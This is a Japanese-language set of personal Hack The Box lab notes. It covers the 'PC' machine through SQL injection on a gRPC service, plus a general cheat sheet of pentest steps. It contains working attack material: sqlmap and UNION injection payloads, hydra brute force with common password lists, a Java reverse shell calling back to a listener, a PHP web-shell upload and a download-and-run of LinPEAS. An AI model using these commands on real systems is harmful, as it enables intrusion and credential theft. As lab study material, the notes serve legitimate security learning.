# Machine - PC

　Step0：

　　ターゲットドメインの確定->paper.htb

　Step1：

　　サブドメインの列挙 -> office.paper, chat.office.paper
　　
　Step2：

　　エンドポイントの抽出

　Step3：

　　パラメータの抽出

　Step4：

　　スキャンの開始
　　
## port scan

SSH と #gRPC(50051) のポートが開いている。
ポート全スキャンをしないと見つからなかった。 
「–min-rate」は1秒あたりに送信するパケット数を指定できて、多いほど調査が早い。

```text
┌──(kali㉿kali)-[~/htb/pc]
└─$ nmap -p- -sC -sV --min-rate 5000 10.10.11.214 -oN nmappc -Pn
# Nmap 7.91 scan initiated Fri Aug  4 20:38:07 2023 as: nmap -p- -sC -sV --min-rate 5000 -oN nmap.log -Pn pc.htb                         
Nmap scan report for pc.htb (10.10.11.214)                                                                                               
Host is up (0.26s latency).                                                                                                              
Not shown: 65533 filtered ports                                                                                                          
PORT      STATE SERVICE VERSION                                                                                                          
22/tcp    open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.7 (Ubuntu Linux; protocol 2.0)                                                     
| ssh-hostkey:                                                                                                                           
|   3072 91:bf:44:ed:ea:1e:32:24:30:1f:53:2c:ea:71:e5:ef (RSA)                                                                           
|   256 84:86:a6:e2:04:ab:df:f7:1d:45:6c:cf:39:58:09:de (ECDSA)                                                                          
|_  256 1a:a8:95:72:51:5e:8e:3c:f1:80:f5:42:fd:0a:28:1c (ED25519)                                                                        
50051/tcp open  unknown                                                                                                                  
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.o
rg/cgi-bin/submit.cgi?new-service :                                                                                                      
SF-Port50051-TCP:V=7.91%I=7%D=8/4%Time=64CD9A34%P=x86_64-pc-linux-gnu%r(NU           
```

## Access

### gRPCに繋いでみる。

[awsome gRPC](https://github.com/grpc-ecosystem/awesome-grpc#tools-gui)でgRPCのツールを探してみると[gRPC UI](https://github.com/fullstorydev/grpcui)がスターが多かったので、これを使ってみる。
postmanのgRPCバージョンのようなツールみたいだ。

httpアクセスする際は "-plaintext"と指定する必要があるみたいだ。
これで"http://127.0.0.1:34529/" にアクセスできる。
```text
┌──(kali㉿kali)-[~]
└─$ ./go/bin/grpcui pc.htb:50051
Failed to dial target host "pc.htb:50051": tls: first record does not look like a TLS handshake
                                                                   
┌──(kali㉿kali)-[~]
└─$ ./go/bin/grpcui -plaintext pc.htb:50051                    1 ⨯
gRPC Web UI available at http://127.0.0.1:34529/
/usr/bin/xdg-open: 882: www-browser: not found
/usr/bin/xdg-open: 882: links2: not found
/usr/bin/xdg-open: 882: elinks: not found
/usr/bin/xdg-open: 882: links: not found
/usr/bin/xdg-open: 882: lynx: not found
/usr/bin/xdg-open: 882: w3m: not found
xdg-open: no method available for opening 'http://127.0.0.1:34529/'
Failed to open browser: exit status 3                                                  
```

![[./assets/Pasted image 20230805105144.png]]


試しに、admin/adminでログインすると、成功した。

* Respoinse Data
{
  "message": "Your id is 487."
}

* Response Trailers
token	b'eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJ1c2VyX2lkIjoiYWRtaW4iLCJleHAiOjE2OTEyMzUwMTV9.kdnwvXSfzWYWWH9pqlCRijW6SkaVogtv13MwQI5WZaw'


#### BurpsuiteでリクエストをSQLiを探索

id部分にSQLiを仕込めないか調査する。
ハンバーガーボタンから"Copy to file"でファイルに書き込み、id部分をアスタリスクにする。
```
┌──(kali㉿kali)-[~/htb/pc]
└─$ cat req.burp
POST /invoke/SimpleApp.getInfo HTTP/1.1
Host: 127.0.0.1:34529
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:78.0) Gecko/20100101 Firefox/78.0
Accept: */*
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
Content-Type: application/json
x-grpcui-csrf-token: X2p3CBN8l-1rJreHhgWCk8bPVGMFrHWKUkCv_K0qsCQ
X-Requested-With: XMLHttpRequest
Content-Length: 193
Origin: http://127.0.0.1:34529
Connection: close
Referer: http://127.0.0.1:34529/
Cookie: _grpcui_csrf_token=X2p3CBN8l-1rJreHhgWCk8bPVGMFrHWKUkCv_K0qsCQ

{"metadata":[{"name":"token","value":"eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJ1c2VyX2lkIjoiYWRtaW4iLCJleHAiOjE2OTEyMTE0MTV9.995pxfzZ6tJ13SnctqasX53StHy30_w1ob52_SDbzks"}],"data":[{"id":"*"}]}
```


sqlmapを実行すると、UNION queryでSQLiできること、accountsテーブルにadminがあることがわかる。
ただadmin/adminはすでにわかっている・・・。
```
sqlmap -r req.burp  --batch --dump
...
    Type: UNION query
    Title: Generic UNION query (random number) - 3 columns
    Payload: {"metadata":[{"name":"token","value":"eyJ0eXAiOiJKV1QiL
CJhbGciOiJIUzI1NiJ9.eyJ1c2VyX2lkIjoiYWRtaW4iLCJleHAiOjE2OTEyMTE0MTV9
.995pxfzZ6tJ13SnctqasX53StHy30_w1ob52_SDbzks"}],"data":[{"id":"-2505
 UNION ALL SELECT CHAR(113,98,120,122,113)||CHAR(75,106,108,106,103,
104,75,78,90,122,83,104,111,73,70,67,82,80,118,76,71,66,98,116,67,68
,100,98,116,114,100,113,100,80,89,75,116,84,114,115)||CHAR(113,106,9
8,120,113)-- hQNJ"}]}
---
[20:54:01] [INFO] the back-end DBMS is SQLite
back-end DBMS: SQLite
[20:54:01] [INFO] fetching tables for database: 'SQLite_masterdb'
[20:54:01] [INFO] fetching columns for table 'accounts' 
[20:54:01] [INFO] fetching entries for table 'accounts'
Database: <current>
Table: accounts
[1 entry]
+----------+----------+
| password | username |
+----------+----------+
| admin    | admin    |
+----------+----------+
```


gRPC UIの画面にて、idに下記をリクエストを入れて
accountsテーブルのusernameカラム数を見てみると"2"だった。

```
123 union select count(username) from accounts

{
  "message": "2"
}
```

２ユーザー登録されているものの
gRPCのレスポンスとして、１行しか返せないようだ。

limit と offsetを使ってほしいところだけを取得すると
sau/HereIsYourPassWord1431 というID/PWの組み合わせが見つかった。
```
123 union select username from accounts limit 1 offset 1
{
  "message": "sau"
}

123 union select password from accounts limit 1 offset 0
{
  "message": "HereIsYourPassWord1431"
}

123 union select username from accounts limit 1 offset 1
{
  "message": "admin"
}

```


### SSHでアクセス

sau/HereIsYourPassWord1431 でSSHログインできた。
get user flag !



ーーーーーー
### MySQLに繋いでみる。
```text
$mysql -u root -h 10.129.182.210
```

### RemoteDesctopに繋いでみる。
```text
┌─[htb-meruneru@htb-4ygdk8b8dx]─[~]
└──╼ $xfreerdp /v:10.129.185.113 /cert:ignore /u:Administrator
```

### SMBに繋いでみる。
```text
┌─[htb-meruneru@htb-4ygdk8b8dx]─[~]
└──╼ $smbclient -L 10.129.185.108 
Enter WORKGROUP\htb-meruneru's password: 

	Sharename       Type      Comment
	---------       ----      -------
	ADMIN$          Disk      Remote Admin
	C$              Disk      Default share
	IPC$            IPC       Remote IPC
	WorkShares      Disk     

┌─[✗]─[htb-meruneru@htb-4ygdk8b8dx]─[~]
└──╼ $smbclient  //10.129.185.108/WorkShares
Enter WORKGROUP\htb-meruneru's password: 
Try "help" to get a list of possible commands.
smb: \> 
smb: \> ls
  .                                   D        0  Mon Mar 29 08:22:01 2021
  ..                                  D        0  Mon Mar 29 08:22:01 2021
  Amy.J                               D        0  Mon Mar 29 09:08:24 2021
  James.P                             D        0  Thu Jun  3 08:38:03 2021

smb: \> get Amy.J\worknotes.txt 
getting file \Amy.J\worknotes.txt of size 94 as Amy.J\worknotes.txt (0.3 KiloBytes/sec) (average 0.3 KiloBytes/sec)
smb: \> get James.P\flag.txt 
getting file \James.P\flag.txt of size 32 as James.P\flag.txt (0.1 KiloBytes/sec) (average 0.2 KiloBytes/sec)
smb: \> 

```

### #impacket というpythonライブラリでWindowsにアクセスすることもできることもある。

```text
┌──(kali㉿kali)-[~/tool/impacket]
└─$ psexec.py administrator:@10.129.59.146
                                                       
```

### ブラウザにログインして、ログイン画面でSQL Injectionしてみる。
```text
username: admin '#
password: tekitou
```

### ブラウザにログインして、それっぽいID/PWで試し見る
#hydra で事前に用意したID/Passのそれぞれの組み合わせでログインできないかBruteForceで試す。

```
┌──(kali㉿kali)-[~/htb/markup]
└─$ hydra -L ids.txt -P pass.txt 10.129.95.225 http-post-form "/:username=^USER^&password=^PASS^:Wrong Credentials"
Hydra v9.1 (c) 2020 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2021-11-22 09:05:29
[DATA] max 16 tasks per 1 server, overall 16 tasks, 50 login tries (l:5/p:10), ~4 tries per task
[DATA] attacking http-post-form://10.129.95.225:80/:username=^USER^&password=^PASS^:Wrong Credentials
[80][http-post-form] host: 10.129.95.225   login: admin   password: password
1 of 1 target successfully completed, 1 valid password found
Hydra (https://github.com/vanhauser-thc/thc-hydra) finished at 2021-11-22 09:05:35

```

```text
admin:admin
guest:guest
user:user
root:root
administrator:password
```

[The top 10 most common passwords list 2021](https://cybernews.com/best-password-managers/most-common-passwords/) を試し見る。
```text
123456
123456789
qwerty
password
12345
qwerty123
1q2w3e
12345678
111111
1234567890
```

### ソフトバージョンをもとに、github等で脆弱性まとめがないか

### mfsconsole関連で攻撃方法がないか調べてみる。

## Foothold
### Reverse shellを試してみる。
ローカルマシン側で #netcat でリッスンさせる。
```text
//ローカルマシン
$ nc -lnvp 8000
```
[Reverse Shell Cheat Sheet](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Reverse%20Shell%20Cheatsheet.md)  に色々な言語のReverse Shellがあるので、これをサーバ側で実行させる。


```text
String host="10.0.0.1";
int port=8000;
String cmd="/bin/bash";
Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start();Socket s=new Socket(host,port);InputStream pi=p.getInputStream(),pe=p.getErrorStream(), si=s.getInputStream();OutputStream po=p.getOutputStream(),so=s.getOutputStream();while(!s.isClosed()){while(pi.available()>0)so.write(pi.read());while(pe.available()>0)so.write(pe.read());while(si.available()>0)po.write(si.read());so.flush();po.flush();Thread.sleep(50);try {p.exitValue();break;}catch (Exception e){}};p.destroy();s.close();
```


### phpのリバースシェル
#PHP の #Reverseshell は
```/usr/share/webshells/php/php-reverse-shell.php```にあるファイルを使う。

上記ファイルのIP/portを自身のIPと適当なポートにして
アップロードする。

Attacker側でncを使ってリッスンしておいて、下記URLにアクセスして、
リバースシェルを取ることができる。
```http://10.129.41.80/uploads/php-reverse-shell.php```

### 使いやすいシェル

```
python3 -c'import pty;pty.spawn("/bin/bash")'
```

## 管理者権限を取得

### LinPEAS

権限昇格のための情報を収集する #LinPEAS [github](https://github.com/carlospolop/PEASS-ng/tree/master/linPEAS) を実行する。

strapiサーバにはDNSがないので、kaliローカルに置いたファイルをwgetしてもっていく。

```
kali $ wget https://github.com/carlospolop/PEASS-ng/releases/download/refs%2Fpull%2F260%2Fmerge/linpeas.sh

kali $ python3 -m http.server 8000

strapi@horizontall:/tmp$ wget http://10.10.14.3:8000/linpeas.sh
strapi@horizontall:/tmp$ chmod +x linpeas.sh
strapi@horizontall:/tmp$ ./linpeas.sh

```

```
# Output to file
./linpeas.sh -a > /dev/shm/linpeas.txt #Victim
less -r /dev/shm/linpeas.txt #Read with colors
```

### WinPEAS
#WinPEAS というツールをvictim上で実行すると、エスカレーションするための各種情報を表示することができる。
実行結果のうち、赤文字になっている箇所が脆弱性があり、権限昇格できる情報とのこと。

[WinPEASの実行ファイル](https://github.com/carlospolop/PEASS-ng/blob/master/winPEAS/winPEASexe/binaries/x64/Release/winPEASx64.exe)l

[WinPEASの詳細説明](https://book.hacktricks.xyz/windows/windows-local-privilege-escalation)


### viの権限昇格
[viの権限昇格を紹介しているサイト](https://gtfobins.github.io/gtfobins/vi/#sudo)がのっていて、それを実行すると良かった。
[GTFOBins](https://gtfobins.github.io/)というLinuxコマンドの権限バイパスをする手法がまとまっていた。